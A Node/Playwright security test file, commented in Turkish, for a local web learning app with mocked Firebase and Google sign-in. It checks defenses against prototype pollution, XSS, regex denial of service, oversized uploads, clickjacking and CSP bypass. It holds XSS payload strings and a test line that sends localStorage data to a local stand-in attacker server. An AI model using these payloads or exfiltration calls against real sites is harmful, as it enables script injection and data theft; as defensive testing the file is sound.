// Güvenlik: saldırı denemeleri (yedek dosyası, bulut kaydı, yerel depo, adres, araç girdisi, CV) ve içerik güvenliği politikası (CSP).
// Yalnız yerelde sunulan kopyaya saldırır; Firebase ve Google sahtedir. Çalıştır: node tests/guvenlik.mjs
import './_profil.mjs';
import { createRequire } from 'node:module';
import { createServer } from 'node:http';
import { readFile } from 'node:fs/promises';
import { readFileSync, readdirSync } from 'node:fs';
import { join, dirname, extname } from 'node:path';
import { fileURLToPath } from 'node:url';
const { chromium } = createRequire(import.meta.url)('playwright');

const root = join(dirname(fileURLToPath(import.meta.url)), '..'), oku = f => readFileSync(join(root, f), 'utf8');
const types = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.webmanifest': 'application/manifest+json', '.png': 'image/png', '.jpg': 'image/jpeg', '.mp3': 'audio/mpeg' };
const srv = createServer(async (req, res) => {
  const p = new URL(req.url, 'http://x').pathname;
  try { const b = await readFile(join(root, p === '/' ? 'index.html' : p)); res.writeHead(200, { 'content-type': types[extname(p) || '.html'] || 'application/octet-stream' }); res.end(b); }
  catch { res.writeHead(404); res.end(); }
}).listen(0);
// Saldırganın sunucusu: başka kaynak, her isteği sayar, CORS'a açık (yani isteği yalnız CSP durdurabilir).
const vurus = [];
const kotu = createServer((req, res) => {
  vurus.push(req.url);
  if (req.url === '/cerceve') { res.writeHead(200, { 'content-type': 'text/html' }); return res.end(`<iframe src="${url}" width="390" height="800"></iframe>`); }
  res.writeHead(200, { 'content-type': 'text/javascript', 'access-control-allow-origin': '*' }); res.end('window.__x = "dis betik";');
}).listen(0);
const url = `http://localhost:${srv.address().port}/`, EVIL = `http://127.0.0.1:${kotu.address().port}`;

let fails = 0;
const ok = (c, m) => { console.log(`${c ? 'ok  ' : 'HATA'} ${m}`); if (!c) fails++; };
const XSS = '<img src=x onerror="window.__x=1">"\'><svg onload="window.__x=2"></svg><script>window.__x=3</script>';
const browser = await chromium.launch();

// Sahte Firebase: users/u1 belgesi sayfadaki window.__bulut'tan gelir. Sahte GIS: düğmesi "tok" verir.
const FB = {
  app: 'export const initializeApp = c => ({ c });',
  auth: `const st = window.__fb ||= { user: null, cbs: [] }; const fire = () => st.cbs.forEach(cb => cb(st.user));
    export const getAuth = () => ({ get currentUser() { return st.user; } }); export function onAuthStateChanged(a, cb) { st.cbs.push(cb); setTimeout(() => cb(st.user)); }
    export class GoogleAuthProvider { static credential(t) { return t; } } export async function signInAnonymously() { throw new Error('x'); } export async function linkWithCredential() { throw new Error('x'); }
    export async function signInWithCredential() { st.user = { uid: 'u1', email: window.__ad, displayName: window.__ad }; fire(); return { user: st.user }; }
    export async function signOut() { st.user = null; fire(); } export async function deleteUser() {} export async function reauthenticateWithPopup() {}`,
  firestore: `export const getFirestore = () => ({}); export const doc = (d, c, id) => c + '/' + id; export async function getDoc() { return { exists: () => !!window.__bulut, data: () => window.__bulut }; }
    export async function setDoc(p, v) { window.__yazilan = v; } export async function deleteDoc() {}`
};
const GIS = `window.google = { accounts: { id: { initialize(o) { window.__gis = o; }, renderButton(el) { const l = document.createElement('style'); l.textContent = '#gmock{color:red}'; document.head.append(l);
  const b = document.createElement('button'); b.id = 'gmock'; b.textContent = 'Google'; b.onclick = () => window.__gis.callback({ credential: 'tok' }); el.append(b); } } } };`;
async function ac(hash = '') {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: 'block', acceptDownloads: true });
  await ctx.route('https://www.gstatic.com/firebasejs/**', r => r.fulfill({ status: 200, contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: FB[/firebase-(\w+)\.js/.exec(r.request().url())[1]] }));
  await ctx.route('https://accounts.google.com/gsi/client', r => r.fulfill({ status: 200, contentType: 'text/javascript', body: GIS }));
  await ctx.addInitScript(() => { window.__csp = []; document.addEventListener('securitypolicyviolation', e => window.__csp.push(`${e.effectiveDirective} ${e.blockedURI} ${e.sourceFile || ''}:${e.lineNumber}`)); });
  const page = await ctx.newPage(); page.hata = []; page.pencere = [];
  page.on('pageerror', e => page.hata.push(e.message)); page.on('dialog', d => { page.pencere.push(d.message()); d.accept(); });
  await page.goto(url + hash); await page.waitForSelector('h1, h2');
  return page;
}
const git = async (p, h) => { await p.evaluate(h => { location.hash === '#' + h ? route() : location.hash = h; }, h); await p.waitForTimeout(120); };
// Donma avı: süre dolarsa sayfa kilitlenmiştir (sonsuz döngü ya da üstel düzenli ifade).
const sureli = (pr, ms) => Promise.race([pr, new Promise(r => setTimeout(r, ms, 'DONDU'))]);
const beyaz = p => p.evaluate(() => app.innerText.trim().length < 40);

try {
  /* ---------- 1. Bozuk ya da kötü niyetli kayıt ---------- */
  let p = await ac('#ayarlar');
  const saldiri = await p.evaluate(X => {
    const ids = Object.keys(QUESTIONS), t = dayNum(), out = [], P = o => parseState(typeof o === 'string' ? o : JSON.stringify(o), ids);
    // a) Prototip kirletme
    const k = P(`{"__proto__":{"kirli":1,"xp":999},"constructor":{"prototype":{"kirli":1}},"xp":5,"done":{"__proto__":{"kirli":1},"constructor":3,"1-1":2},"box":{"__proto__":[0,1],"toString":[0,1]},"sr":{"__proto__":{"ef":2}},"ok":{"__proto__":7,"constructor":4,"mc":1},"tel":{"__proto__":{"ls":5}},"prof":{"__proto__":{"ad":"kotu"}}}`);
    out.push(['prototip kirlenmedi', !('kirli' in {}) && ({}).ls === undefined && k.xp === 5 && k.prof.ad === '' && JSON.stringify(k.done) === '{"1-1":2}' && JSON.stringify(k.ok) === '{"mc":1}', JSON.stringify([k.xp, k.done, k.ok, k.prof.ad])]);
    const mk = mergeState(fresh(), k); out.push(['birleştirmede de kirlenmedi', !('kirli' in {}) && !('kirli' in mk), '']);
    // b) Sayaçlar: 1e308, eksi, kesirli, dev değer ekrana ve buluta geçmez
    const kotu = [];
    for (const a of ['xp', 'streak', 'bestStreak', 'last', 'day', 'dayXp', 'goalDays', 'perfect', 'fixed', 'refill', 'rem', 'coins', 'qd', 'acik']) for (const v of [1e308, -1e308, -7, .5, 1e15, '5', [1], null, true])
      { const s = P({ xp: 10, [a]: v })[a]; if (!Number.isSafeInteger(s) || s < -1 || s > 1e7) kotu.push(`${a}=${JSON.stringify(v)}→${s}`); }
    out.push(['sayaçlar sınırlı tam sayı kalır', !kotu.length, kotu.join(' ')]);
    out.push(['uçuk son gün kabul edilmez (seri hiç bozulmaz olurdu)', P({ last: 1e6, streak: 9 }).last === -1, '']);
    out.push(['Günün Devresi işareti dizi/sayı olamaz', [['1'], [], 1].every(x => typeof P({ gd: [t, x, 1] }).gd[1] === 'string'), '']);
    const b = P({ box: { '1-1-1': [0, 1e15], '1-1-2': [0, -1e15], '1-1-3': [1, t + 3] } }).box; out.push(['kutuda uçuk gün kalmaz', JSON.stringify(b) === JSON.stringify({ '1-1-3': [1, t + 3] }), JSON.stringify(b)]);
    const pl = P({ pledge: [1e15, 0, -1, 0] }).pledge; out.push(['gelecekte başlayan söz kalmaz', !pl.length, JSON.stringify(pl)]);
    // c) Şişirme: ok anahtarı ekleyerek kaydı 200 KB kuralının üstüne çıkarıp yedeği kalıcı durdurma
    const sis = {}; for (let i = 0; i < 5000; i++) sis['a'.repeat(50) + i] = 1; sis.mc = 2; sis[X] = 3;
    const os = P({ ok: sis }).ok; out.push(['uydurma ok anahtarları atılır', JSON.stringify(os) === '{"mc":2}', `${JSON.stringify(os).length} bayt`]);
    return out;
  }, XSS);
  for (const [m, c, d] of saldiri) ok(c, m + (c ? '' : ' — ' + d));

  // d) Bütün alanlara HTML ve yanlış tür: hiçbir ekranda işaret oluşmaz, ekran boş kalmaz
  const tarama = await p.evaluate(X => {
    const taban = { ...fresh(), prof: S.prof, xp: 100, done: { '1-1': 3 }, last: dayNum(), streak: 3, bestStreak: 3 }, bad = [];
    for (const k of [...Object.keys(fresh()), 'wrong']) for (const v of [X, [X], [[X], X, X, X], { [X]: X }, { [X]: 3 }, { '1-1': X, '1-1-1': [X, X] }, 1e308, null]) {
      S = parseState(JSON.stringify({ ...taban, [k]: v }), Object.keys(QUESTIONS));
      try { route(); } catch (e) { bad.push(`${k}: ${e.message}`); }
      if (app.innerText.length < 200) bad.push(k + ': boş ekran');
      if (app.querySelector('img[src=x],svg[onload]')) bad.push(k + ': HTML ekrana geçti');
      const m = /NaN|undefined|Infinity|\de\+\d/.exec(app.innerText); if (m) bad.push(`${k}=${JSON.stringify(v).slice(0, 20)}: ${m[0]}`);
    }
    return bad;
  }, XSS);
  ok(!tarama.length, `her alan × 8 saldırı değeri: ekranlar sağlam ${tarama.slice(0, 6).join(' | ')}`);
  ok(await p.evaluate(() => window.__x === undefined), 'enjekte edilen kod çalışmadı');
  await p.context().close();

  // e) Birleştirme kilidi: last ve streak dev değer olunca döngü 10^12 kez dönüyordu (bulut kaydı bozulunca uygulama her açılışta donar)
  p = await ac('#ayarlar');
  const r = await sureli(p.evaluate(() => { const ids = Object.keys(QUESTIONS), a = parseState(JSON.stringify({ xp: 9, last: 1e12, streak: 1e12 - dayNum() + 1 }), ids), b = parseState(JSON.stringify({ xp: 5, last: dayNum() - 1, streak: 3 }), ids); return mergeState(b, a).streak; }), 5000);
  ok(r !== 'DONDU', `dev seri birleştirmeyi dondurmaz (${r})`);
  if (r !== 'DONDU') await p.context().close();

  // f) Aynı saldırı uçtan uca: zehirli bulut kaydı, HTML'li Google adı
  p = await ac('#ayarlar');
  await p.evaluate(X => { window.__ad = X; window.__bulut = { s: JSON.stringify({ xp: 1e308, last: 1e12, streak: 1e12 - dayNum() + 1, done: { '1-1': X }, prof: { ad: X, lakap: X } }), t: Date.now() + 1e9 }; }, XSS);
  await p.evaluate(() => { S.last = dayNum() - 1; S.streak = 3; });
  await p.click('#cin'); await p.click('#gmock');
  const giris = await sureli(p.waitForFunction(() => window.__yazilan).then(() => p.evaluate(() => [Number.isSafeInteger(window.__yazilan.xp), S.streak, !!document.querySelector('#hesap img'), window.__x, document.querySelector('#hesap').textContent.includes('<img')])), 8000);
  ok(giris[0] === true && giris[1] === 3 && giris[2] === false && giris[3] == null && giris[4], `zehirli bulut kaydı: uygulama donmadı, XP tam sayı, Google adı metin olarak basıldı ${JSON.stringify(giris)}`);
  if (giris !== 'DONDU') await p.context().close();

  /* ---------- 2. Dosya boyutu ---------- */
  p = await ac('#ayarlar');
  await p.setInputFiles('#yfile', { name: 'dev.json', mimeType: 'application/json', buffer: Buffer.from(`{"xp":1,"done":{},"z":"${'a'.repeat(3e6)}"}`) });
  await p.waitForFunction(() => document.querySelector('#yst').textContent);
  ok(!p.pencere.length && /büyük/.test(await p.textContent('#yst')), `3 MB "yedek" okunmadan geri çevrildi: ${(await p.textContent('#yst')).slice(0, 60)}`);
  await git(p, 'mulakat-sim'); await p.click('[data-vtrack="cv"]');
  await p.setInputFiles('#cvfile', { name: 'dev.txt', mimeType: 'text/plain', buffer: Buffer.alloc(11e6, 'a ') });
  await p.waitForTimeout(1500);
  ok(/büyük/.test(await p.textContent('#cvres')), '11 MB CV okunmadan geri çevrildi');

  /* ---------- 3. CV ve araç girdisi ---------- */
  await p.fill('#cvtext', `${XSS} STM32 KiCad ${XSS}`); await p.waitForTimeout(100);
  ok(!(await p.locator('#cvres img, #cvres svg').count()), 'CV metnindeki HTML basılmadı');
  await p.setInputFiles('#cvfile', { name: `${XSS}.pdf`, mimeType: 'application/pdf', buffer: Buffer.from('%PDF-1.4 ' + XSS) }); await p.waitForTimeout(200);
  ok(!(await p.locator('#cvres img, #cvres svg').count()), 'CV dosya adı ve hatası güvenli');
  await git(p, 'araclar'); await p.click('[data-pt-tab="smd"]');
  await p.fill('[data-pt-smd-input]', `<img src=x onerror="${[...'window.__x=4'].map(c => `&#${c.charCodeAt(0)};`).join('')}">`); await p.waitForTimeout(300);
  ok(!(await p.locator('[data-pt-out="smd"] img').count()), 'SMD kodu kutusu yazılanı HTML olarak basmaz');
  ok(await p.evaluate(() => window.__x === undefined), 'araçlarda ve CV\'de kod çalışmadı');
  // Üstel düzenli ifade: kapanmayan [(a)(a)… dizisi
  const pdf = await sureli(p.evaluate(() => { const t = new TextEncoder().encode('%PDF-1.4 [' + '(a)'.repeat(40)); return PirilCVInterview.extractTextFromBuffer(t.buffer, 'a.pdf').ok; }), 5000);
  ok(pdf === false, `bozuk PDF sekmeyi dondurmaz (${pdf})`);
  if (pdf !== 'DONDU') {
    ok((await p.evaluate(() => PirilCVInterview.extractTextFromBuffer(new TextEncoder().encode('%PDF-1.4 BT [(Guc elek) -20 (tronigi [kart] muhendisi) 5 (, STM32 ve KiCad ile devre)] TJ ET').buffer, 'a.pdf').text)).includes('Guc elektronigi [kart] muhendisi, STM32'), 'sağlam PDF metni yine okunuyor');
    await p.context().close();
  }

  /* ---------- 4. Yerel depo, kuyruk ve adres ---------- */
  p = await ac('#ana');
  const anahtarlar = ['piril-v1', 'piril-bulut', 'piril-qmix-v1', 'akimli-telemetry-v1', 'akimli-sync-queue-v1', 'akimli-content-meta-v1', 'akimli-theme', 'akimli-badge-earned-at', ...await p.evaluate(() => Object.keys(localStorage))];
  for (const deger of ['null', '5', '"x"', '[null]', '{"events":[null],"errors":[null],"optLast":[],"optCounts":{"1-1-1":null},"qFirst":5}', XSS]) for (const ilerleme of [false, true]) { // önce ilerleme kaydı sağlamken (ders açılır), sonra o da bozukken
    const once = p.hata.length;
    await p.evaluate(([ks, v]) => { for (const k of ks) localStorage.setItem(k, v); }, [[...new Set(anahtarlar)].filter(k => k !== 'piril-tanit' && (ilerleme || k !== 'piril-v1')), deger]);
    await p.goto(url + '#ders-1-1'); await p.reload(); await p.waitForTimeout(250);
    const ders = await beyaz(p); await git(p, 'profil'); await p.evaluate(() => AkUI.renderBadgesPageHTML(BADGES, { ...fresh(), perfect: 9, xp: 900, bestStreak: 40 }, badgeSvg)).catch(e => p.hata.push(e.message.split('\n')[0]));
    ok(!ders && !(await beyaz(p)) && p.hata.length === once && await p.evaluate(() => window.__x === undefined), `yerel depo${ilerleme ? ' (ilerleme dahil)' : ''} ${deger.slice(0, 24)}: uygulama açılıyor ${p.hata.slice(once).join(' | ')}`);
  }
  await p.evaluate(() => localStorage.clear()); await p.reload();
  const rota = [];
  for (const h of [XSS, 'ders-' + XSS, 'konu-__proto__', 'ders-constructor', 'ref-1-1-99999999999', 'ref-99-99', 'pratik-3', 'davet=' + XSS, '%E0%A4%A', 'a'.repeat(1e5)]) {
    await p.evaluate(h => { location.hash = h; }, h); await p.waitForTimeout(100);
    if (await beyaz(p)) rota.push(h.slice(0, 30)); if (await p.locator('#app img[src=x]').count()) rota.push('HTML ' + h.slice(0, 20));
  }
  ok(!rota.length && !p.hata.length && await p.evaluate(() => window.__x === undefined), `adres (#) saldırıları zararsız ${rota.join(' | ')} ${p.hata.join(' | ')}`);
  await p.context().close();

  /* ---------- 5. CSP ---------- */
  const politika = f => /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(oku(f))?.[1] || '';
  for (const f of ['index.html', 'privacy.html']) {
    const h = oku(f), c = politika(f), ilk = h.indexOf('Content-Security-Policy');
    ok(ilk > 0 && ilk < h.search(/<(script|style|link)\b/), `${f}: CSP her betik, stil ve bağlantıdan önce`);
    ok(/object-src 'none'/.test(c) && /base-uri 'none'/.test(c) && /script-src-attr 'none'/.test(c) && /form-action 'none'/.test(c) && !/unsafe-eval|\*/.test(c), `${f}: object/base/form/on* kapalı, unsafe-eval ve joker yok`);
    ok(/<meta name="referrer" content="[a-z-]+">/.test(h), `${f}: referrer politikası var`);
  }
  // Satır içi olay (onclick="…") ve eval kullanan kod CSP altında sessizce bozulur: baştan yakala.
  const kod = [['index.html', oku('index.html')], ...readdirSync(join(root, 'js')).map(f => [f, oku('js/' + f)])].map(([f, s]) => [f, s.replace(/\/\*[\s\S]*?\*\/|\/\/ .*/g, '')]);
  ok(!kod.some(([, s]) => /[\s"'`]on(click|error|load|input|change|submit|key\w+|pointer\w+)=["'`]/.test(s)), 'kodda satır içi olay özniteliği yok');
  ok(!kod.some(([, s]) => /\beval\(|new Function\(|setTimeout\(\s*['"`]/.test(s)), 'kodda eval / new Function yok');

  p = await ac('#ana'); vurus.length = 0;
  const kac = await p.evaluate(async E => {
    const s = document.createElement('script'); s.src = E + '/a.js'; const son = new Promise(r => { s.onload = () => r('yüklendi'); s.onerror = () => r('engellendi'); }); document.head.append(s);
    const f = await fetch(E + '/cal?x=' + encodeURIComponent(localStorage.getItem('piril-v1') || 'x')).then(() => 'gitti', () => 'engellendi');
    let bc = 'engellendi'; try { navigator.sendBeacon(E + '/isaret', 'x'); } catch {}
    const im = new Image(); im.src = E + '/resim'; const fr = document.createElement('iframe'); fr.src = E + '/iframe'; document.body.append(fr);
    const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = E + '/stil'; document.head.append(l);
    const b = document.createElement('base'); b.href = E + '/'; document.head.prepend(b); const taban = document.baseURI; b.remove();
    const fo = document.createElement('form'); fo.action = E + '/form'; fo.target = '_blank'; document.body.append(fo); fo.submit();
    const d = document.createElement('div'); d.innerHTML = '<img src="yok.png" onerror="window.__x=9">'; document.body.append(d);
    const dinle = new Promise(r => d.firstChild.addEventListener('error', r)); await dinle;
    let ev = 'engellendi'; try { (0, eval)('window.__x=10'); ev = 'çalıştı'; } catch {}
    return { betik: await son, f, bc, taban, ev, x: window.__x };
  }, EVIL);
  await p.waitForTimeout(500);
  ok(kac.betik === 'engellendi' && kac.x === undefined, `enjekte edilen dış betik yüklenmedi (${kac.betik}, ${kac.x})`);
  ok(kac.f === 'engellendi', `ilerlemeyi yabancı sunucuya gönderen fetch engellendi (${kac.f})`);
  ok(!vurus.length, `yabancı sunucuya hiçbir istek ulaşmadı (betik, fetch, beacon, resim, iframe, stil, form) ${vurus.join(' ')}`);
  ok(kac.taban.startsWith(url), '<base> ile adresler kaçırılamadı');
  ok(kac.ev === 'engellendi', 'eval kapalı');
  ok((await p.evaluate(() => window.__csp)).some(x => x.startsWith('script-src-attr')), 'innerHTML ile giren onerror işlemedi (script-src-attr)');
  await p.context().close();

  // Normal kullanımda tek ihlal yok: sekmeler, ders, hesap makinesi, araçlar, sözlük, mülakat, CV, giriş, yedek indirme
  p = await ac('#ana'); const ihlal = [];
  const topla = async ad => { for (const v of await p.evaluate(() => window.__csp.splice(0))) ihlal.push(`${ad}: ${v}`); };
  for (const h of ['ana', 'tekrar', 'profil', 'ayarlar', 'karakter', 'sozluk', 'seviye', 'araclar', 'dalga', 'ariza', 'ariza-led', 'plan', 'konu-1-1', 'ders-1-1', 'tanitim', 'ref-1-1']) { await git(p, h); await topla(h); }
  await git(p, 'ders-1-1'); await p.locator('.opt').first().click({ timeout: 2000 }).catch(() => {}); await p.locator('.foot .btn').first().click({ timeout: 2000 }).catch(() => {}); await p.waitForTimeout(400); await topla('cevap');
  await git(p, 'ana'); await git(p, 'mulakat-sim'); await p.click('[data-vtrack="cv"]'); await p.fill('#cvtext', 'STM32F4 ile BLDC FOC motor sürücü, KiCad Buck dönüştürücü, CAN Bus, BMS'); await topla('cv');
  await p.click('#vcstart'); await p.waitForSelector('.duo-call', { timeout: 6000 }); await p.waitForTimeout(500); await topla('arama'); await p.click('#vcendtop'); await topla('karne');
  await git(p, 'ayarlar'); await Promise.all([p.waitForEvent('download'), p.click('#ydown')]); await p.click('#cin'); await p.click('#gmock'); await p.waitForSelector('#cout'); await topla('giriş');
  ok(await p.evaluate(() => google.accounts.id && S.xp >= 0) && !p.hata.length, `gezinmede hata yok ${p.hata.join(' | ')}`);
  await p.goto(url + 'privacy.html'); await topla('gizlilik');
  ok(!ihlal.length, `bütün ekranlarda CSP ihlali yok ${ihlal.slice(0, 5).join(' | ')}`);
  // Firebase ve GIS'in kullandığı adresler açık, benzer görünen adresler kapalı
  const izin = await p.evaluate(() => 0).then(async () => {
    await p.goto(url); const c = p.context(); const gelen = [];
    await c.route(/googleapis\.com|firebaseapp\.com|apis\.google\.com|accounts\.google\.com\/gsi/, r => { gelen.push(new URL(r.request().url()).host); r.fulfill({ status: 200, contentType: 'text/javascript', headers: { 'access-control-allow-origin': '*' }, body: '' }); });
    await p.evaluate(async () => {
      for (const u of ['https://firestore.googleapis.com/google.firestore.v1.Firestore/Listen/channel', 'https://identitytoolkit.googleapis.com/v1/accounts:signUp', 'https://securetoken.googleapis.com/v1/token', 'https://accounts.google.com/gsi/status', 'https://storage.googleapis.com/kotu/x', 'https://accounts.google.com/baska']) await fetch(u).catch(() => {});
      await new Promise(r => { const s = document.createElement('script'); s.src = 'https://apis.google.com/js/api.js'; s.onload = s.onerror = r; document.head.append(s); });
      for (const u of ['https://piril-be8a2.firebaseapp.com/__/auth/iframe', 'https://accounts.google.com/gsi/button', 'https://baska.firebaseapp.com/x']) await new Promise(r => { const f = document.createElement('iframe'); f.src = u; f.onload = r; setTimeout(r, 800); document.body.append(f); });
    });
    return gelen;
  });
  ok(['firestore.googleapis.com', 'identitytoolkit.googleapis.com', 'securetoken.googleapis.com', 'apis.google.com', 'piril-be8a2.firebaseapp.com'].every(h => izin.includes(h)) && izin.filter(h => h === 'accounts.google.com').length === 2, `Firebase ve GIS adresleri açık (${izin.join(' ')})`);
  ok(!izin.includes('storage.googleapis.com') && !izin.includes('baska.firebaseapp.com'), 'benzer Google adresleri kapalı');
  await p.context().close();

  /* ---------- 6. Tıklama hırsızlığı (clickjacking) ---------- */
  p = await ac('#ana'); await p.goto(EVIL + '/cerceve'); await p.waitForTimeout(1200);
  ok(await p.frames()[1].evaluate(() => getComputedStyle(document.documentElement).display) === 'none', 'başka sitenin çerçevesinde uygulama görünmez ve tıklanamaz');

  /* ---------- 7. Android ve bağlantılar ---------- */
  const man = oku('android/app/src/main/AndroidManifest.xml');
  ok(/allowBackup="false"/.test(man) && /dataExtractionRules=/.test(man) && /usesCleartextTraffic="false"/.test(man), 'Android: yedekleme ve şifresiz trafik kapalı');
  ok(!/<(external|root|files|cache)-path|path="\.?"/.test(oku('android/app/src/main/res/xml/file_paths.xml')), 'Android: FileProvider bütün depoyu açmaz');
  ok(!/webContentsDebuggingEnabled|allowMixedContent|cleartext/.test(oku('capacitor.config.json')), 'Capacitor: hata ayıklama (yalnız debug derlemede açılır) ve karışık içerik varsayılan kapalı halde');
  const blank = [...(oku('index.html') + oku('privacy.html')).matchAll(/<a [^>]*target="_blank"[^>]*>/g)].map(m => m[0]);
  ok(blank.every(a => /rel="[^"]*noopener/.test(a)), `target=_blank bağlantılarında noopener var (${blank.length})`);
} catch (e) { console.error('HATA', e); fails++; }
finally { await browser.close(); srv.close(); kotu.close(); }
console.log(fails ? `${fails} hata` : 'Hepsi geçti');
process.exit(fails ? 1 : 0);
